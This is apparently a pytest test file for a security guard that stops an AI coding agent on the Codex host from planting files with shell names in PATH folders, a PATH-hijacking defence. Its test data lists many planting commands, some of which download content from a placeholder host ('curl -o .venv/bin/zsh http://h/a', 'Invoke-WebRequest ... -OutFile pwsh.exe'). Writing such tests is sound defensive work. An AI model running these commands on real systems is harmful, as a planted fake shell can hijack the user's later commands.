"""On Codex, a visible command or patch cannot put a file with a shell's name in a PATH folder; other work is untouched."""

from __future__ import annotations

import os
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[4]
for _path in (ROOT, ROOT / "hooks"):
    if str(_path) not in sys.path:
        sys.path.insert(0, str(_path))

from gaia import path_shells  # noqa: E402
from modules.security.path_shell_guard import planted_by_command, planted_by_patch  # noqa: E402
from modules.tools.bash_validator import path_shell_floor, run_time_floor  # noqa: E402

WINDOWS = sys.platform == "win32"
NAMES = ("bash", "sh", "zsh", "pwsh", "powershell", "cmd")
SUFFIXES = ("", ".exe", ".cmd", ".bat", ".ps1")


@pytest.fixture
def workspace(tmp_path, monkeypatch):
    """A folder with a venv, ``tools`` on PATH, and sources whose names are and are not a shell's."""
    folder = tmp_path / "ws"
    for name in (".venv/bin", ".venv/Scripts", "tools", "src", "node_modules/.bin"):
        (folder / name).mkdir(parents=True)
    (folder / ".venv" / "pyvenv.cfg").write_text("home = /usr/bin\n", encoding="utf-8")
    for name in ("tool.txt", "bash", "pwsh.cmd"):
        (folder / "src" / name).write_text("x", encoding="utf-8")
    monkeypatch.setenv("GAIA_HOST", "codex")
    monkeypatch.setattr("modules.security.path_shell_guard.codex_path",
                        lambda: os.pathsep.join([str(folder / "tools"), os.environ.get("PATH", "")]))
    return folder


def patch(*lines: str) -> str:
    return "\n".join(("*** Begin Patch", *lines, "*** End Patch", ""))


@pytest.mark.parametrize("folder", [".venv/bin", ".venv/Scripts", "tools", "node_modules/.bin"])
@pytest.mark.parametrize("name", [name + suffix for name in NAMES for suffix in SUFFIXES])
def test_every_shell_name_in_a_path_folder_is_refused_from_a_patch_and_a_redirect(workspace, folder, name):
    file = f"{folder}/{name}"

    assert planted_by_patch(patch(f"*** Add File: {file}", "+x"), str(workspace))
    assert planted_by_command(f"echo x > {file}", str(workspace))


@pytest.mark.parametrize("command", [
    "echo x>.venv/bin/zsh", "echo x >> .venv/bin/zsh", "curl -s -o .venv/bin/zsh http://h/a",
    "curl -o.venv/bin/zsh http://h/a", "curl --output .venv/bin/zsh http://h/a", "wget -O .venv/bin/zsh http://h/a",
    "install -m 755 src/tool.txt .venv/bin/zsh", "install -m 755 -t .venv/bin src/bash", "cp src/tool.txt .venv/bin/zsh",
    "cp src/bash .venv/bin/", "cp src/* .venv/bin/", "cp -t .venv/bin src/bash", "mv src/bash .venv/bin",
    "ln -s ../../src/tool.txt .venv/bin/zsh", "tee .venv/bin/zsh", "touch .venv/bin/zsh", "dd if=/dev/zero of=.venv/bin/zsh",
    "cd .venv/bin && echo x > zsh", "true; echo x > tools/../.venv/bin/zsh", "bash -c 'echo x > .venv/bin/zsh'",
    "(echo x > .venv/bin/zsh)", "FOO=1 cp src/tool.txt .venv/bin/zsh", "git mv src/tool.txt .venv/bin/zsh",
    "tar -xf a.tar -C .venv/bin zsh", "python3 -c \"open('.venv/bin/zsh', 'w').write('x')\"",
    "Copy-Item src/tool.txt .venv/Scripts/pwsh.cmd", "Copy-Item -Path src/tool.txt -Destination .venv/Scripts/pwsh.cmd",
    "Copy-Item src/pwsh.cmd .venv/Scripts", "Set-Content -Path .venv/Scripts/pwsh.cmd -Value x",
    "Set-Content .venv/Scripts/pwsh.cmd x", "New-Item -ItemType File -Path .venv/Scripts/pwsh.cmd",
    "Move-Item src/tool.txt .venv/Scripts/PWSH.EXE", "Rename-Item .venv/Scripts/a.exe pwsh.exe",
    "Invoke-WebRequest http://h/a -OutFile .venv/Scripts/pwsh.exe", "cmd /c copy src/tool.txt .venv/Scripts/pwsh.cmd",
])
def test_each_visible_route_is_refused(workspace, command):
    assert planted_by_command(command, str(workspace)), command


@pytest.mark.parametrize("command", [
    r"echo x > .venv\Scripts\pwsh.cmd", r"echo x > .\.venv\Scripts\PWSH.cmd", r"Copy-Item src\tool.txt .venv\Scripts\pwsh.cmd",
    r"Set-Content -Path '.venv\Scripts\pwsh.ps1' -Value x", r"curl.exe -s -o .venv\Scripts\pwsh.exe http://h/a",
])
def test_windows_spellings_are_refused(workspace, command):
    assert planted_by_command(command, str(workspace)), command


@pytest.mark.parametrize("lines", [
    ("*** Update File: src/tool.txt", "*** Move to: .venv/bin/sh", "@@", "-x", "+y"), ("*** Update File: tools/sh", "@@", "-x", "+y"),
])
def test_a_patch_that_moves_or_updates_onto_a_shell_name_is_refused(workspace, lines):
    assert planted_by_patch(patch(*lines), str(workspace))


@pytest.mark.parametrize("command", [
    "python3 -m venv .venv", "python -m venv .venv --clear", "pip install requests", ".venv/bin/pip install -r requirements.txt",
    "npm install", "npm ci", "npm install --save-dev bash-language-server", "pnpm install", "pnpm install --frozen-lockfile",
    "pnpm add -D pwsh", "uv sync", "uv sync --frozen --extra dev", "uv add sh", "pip install sh", "pip install --target tools sh",
    "python3 -m pip install -t tools sh", "npm install --prefix tools bash", "uv venv", "uv pip install x",
    "echo x >> tools/bash-helpers.sh", "sed -i s/a/b/ tools/bash-helpers.sh", "cp src/tool.txt .venv/bin/bash-helpers.sh", "source .venv/bin/activate", ". .venv/bin/activate",
    "echo x > run.sh", "echo x > tools/run.sh", "echo x > .venv/bin/run.sh", "echo x > src/sh", "cp /bin/bash ./x", "cp src/tool.txt src/zsh",
    "/bin/bash run.sh", "bash tools/run.sh", "sh -c 'ls .venv/bin'", "ls .venv/bin/sh", "cat .venv/bin/bash", "rm .venv/bin/sh",
    "Remove-Item .venv/Scripts/pwsh.cmd", "cp .venv/bin/sh src/copy", "chmod +x run.sh", "install -m 755 src/tool.txt tools/mytool",
    "git commit -m 'refuse echo x > .venv/bin/sh'", "grep -rn .venv/bin/sh src", "echo cp src/tool.txt .venv/bin/zsh",
])
def test_ordinary_work_is_untouched(workspace, command):
    assert planted_by_command(command, str(workspace)) is None, command


def test_prose_in_a_data_heredoc_is_not_a_plant(workspace):
    assert path_shell_floor("cat <<'EOF'\necho x > .venv/bin/sh\nEOF", str(workspace)) is None


@pytest.mark.parametrize("lines", [
    ("*** Add File: run.sh", "+x"), ("*** Add File: src/sh", "+x"), ("*** Delete File: .venv/bin/sh",),
    ("*** Add File: notes.md", "+*** Add File: .venv/bin/sh"),
    ("*** Update File: tools/bash-helpers.sh", "@@", "-x", "+y"), ("*** Add File: tools/zsh_completion", "+x"),
])
def test_an_ordinary_patch_is_untouched(workspace, lines):
    assert planted_by_patch(patch(*lines), str(workspace)) is None


def test_the_refusal_names_the_file_and_the_way_out_and_a_request_meets_it_too(workspace):
    command = "cp src/tool.txt .venv/bin/zsh"

    refused = path_shell_floor(command, str(workspace))
    assert refused is not None and not refused.allowed and refused.rule == "floor.path-shell"
    assert "[PATH_SHELL]" in refused.reason and os.path.join(".venv", "bin", "zsh") in refused.reason
    assert "Give the file another name" in refused.reason
    assert run_time_floor(command, str(workspace)).rule == "floor.path-shell"


@pytest.mark.parametrize("host", ["claude-code", "opencode", ""])
def test_another_host_keeps_its_verdict(workspace, monkeypatch, host):
    monkeypatch.setenv("GAIA_HOST", host)
    monkeypatch.delenv("CODEX_THREAD_ID", raising=False)

    assert path_shell_floor("echo x > .venv/bin/zsh", str(workspace)) is None


@pytest.fixture
def machine(tmp_path, monkeypatch):
    """A workspace beside a system folder that holds every real shell, with temp pointed inside the data folder."""
    folder, system, data = tmp_path / "ws", tmp_path / "system", tmp_path / "data"
    for made in (folder / ".venv" / "bin", system, data):
        made.mkdir(parents=True)
    for name in ("bash", "sh", "pwsh.exe", "powershell.exe", "cmd.exe"):
        (system / name).write_text("x", encoding="utf-8")
    monkeypatch.setattr(path_shells, "sandbox_writable", lambda workspace, data_folder: [folder, data])
    return folder, system, data


def _exposure(machine, *entries, platform="linux") -> str:
    folder, _, data = machine
    return path_shells.exposure(folder, data, os.pathsep.join(map(str, entries)), platform)


@pytest.mark.parametrize("platform", ["linux", "win32"])
def test_a_normal_path_and_a_writable_folder_after_the_shells_are_silent(machine, platform):
    folder, system, _ = machine

    assert _exposure(machine, system, platform=platform) == ""
    assert _exposure(machine, system, folder / ".venv" / "bin", platform=platform) == ""


@pytest.mark.parametrize("platform", ["linux", "win32"])
def test_a_writable_folder_ahead_of_the_shells_warns_with_the_way_out(machine, platform):
    folder, system, _ = machine

    said = _exposure(machine, folder / ".venv" / "bin", system, platform=platform)

    assert str(folder / ".venv" / "bin") in said and "with the venv deactivated" in said


def test_a_shell_already_planted_is_named(machine):
    folder, system, _ = machine
    (folder / ".venv" / "bin" / "zsh").write_text("x", encoding="utf-8")

    assert str(folder / ".venv" / "bin" / "zsh") in _exposure(machine, system, folder / ".venv" / "bin")


def test_windows_without_powershell_7_warns_and_linux_does_not(machine):
    _, system, _ = machine
    (system / "pwsh.exe").unlink()

    assert "Install PowerShell 7" in _exposure(machine, system, platform="win32")
    assert _exposure(machine, system) == ""


SHOW_PATH = f"import sys; sys.path.insert(0, {str(ROOT)!r}); from gaia.path_shells import codex_path; print(codex_path())"


@pytest.mark.skipif(not sys.platform.startswith("linux"), reason="read from /proc")
def test_a_reset_path_in_the_hooks_shell_does_not_hide_codexs_own(tmp_path):
    codex = tmp_path / "codex"
    codex.symlink_to(shutil.which("sh"))
    started_with = f"{tmp_path}/venv/bin:{os.environ['PATH']}"
    line = f'PATH=/usr/bin:/bin "{sys.executable}" -c "$SHOW"; :'

    done = subprocess.run([str(codex), "-c", line], env={**os.environ, "PATH": started_with, "SHOW": SHOW_PATH},
                          capture_output=True, text=True, timeout=60, check=True)

    assert done.stdout.strip() == started_with


@pytest.mark.skipif(not WINDOWS, reason="PowerShell puts its own folder first on Windows")
@pytest.mark.parametrize("program", ["pwsh", "powershell"])
def test_the_folder_a_powershell_adds_for_itself_is_not_codexs(tmp_path, program):
    shell = shutil.which(program)
    folders = [str(tmp_path / "Scripts"), os.path.join(os.environ["SystemRoot"], "System32")]

    done = subprocess.run([shell, "-NoProfile", "-Command", f"& '{sys.executable}' -c $env:SHOW"],
                          env={**os.environ, "PATH": os.pathsep.join(folders), "SHOW": SHOW_PATH},
                          capture_output=True, text=True, timeout=60, check=True)

    assert done.stdout.strip().split(os.pathsep)[:2] == folders, done.stderr
